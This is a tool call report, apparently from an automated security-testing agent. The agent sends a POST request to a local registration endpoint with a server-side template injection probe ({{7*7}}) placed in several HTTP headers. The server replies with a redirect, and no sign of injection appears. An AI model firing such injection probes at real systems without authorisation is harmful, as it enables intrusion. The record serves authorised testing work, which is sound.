# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: post_step1_header_ssti
- **Call ID**: 3IxFH4298c3lFVc3CIyDVDmKP0F

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: csrftoken=uIrh5CPVYG3p0uTrTK1QkEBgYDEcgfl9
    X-Forwarded-For: {{7*7}}
    X-Real-IP: {{7*7}}
    Referer: {{7*7}}
    User-Agent: {{7*7}}
    Accept-Language: {{7*7}}
https: auto
method: POST
post-params: csrfmiddlewaretoken=mrq8MejwdVUZrGwiulwJ5LsFWJCyyO4TGZHfHGYh1rNeh0fzdVnpffTLKc6AETfS&name=headercheck&password=TestPassword123!
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32831/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32831/accounts/register/step1/)
[info] request packet (428 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: {{7*7}}
Cookie: csrftoken=uIrh5CPVYG3p0uTrTK1QkEBgYDEcgfl9
X-Forwarded-For: {{7*7}}
X-Real-IP: {{7*7}}
Referer: {{7*7}}
Accept-Language: {{7*7}}
Content-Type: application/x-www-form-urlencoded
Content-Length: 129

csrfmiddlewaretoken=mrq8MejwdVUZrGwiulwJ5LsFWJCyyO4TGZHfHGYh1rNeh0fzdVnpffTLKc6AETfS&name=headercheck&password=TestPassword123%21
[info] remote 127.0.0.1:32831 is open
[info] dns: 208ns, connect: 725.787µs, server: 15.989032ms, total: 17.794881ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-2636414023.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 12:37:01 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=97va1jug1r8h1mkhxyrielpoxn19j3uv; expires=Fri, 04 Dec 2026 12:37:01 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
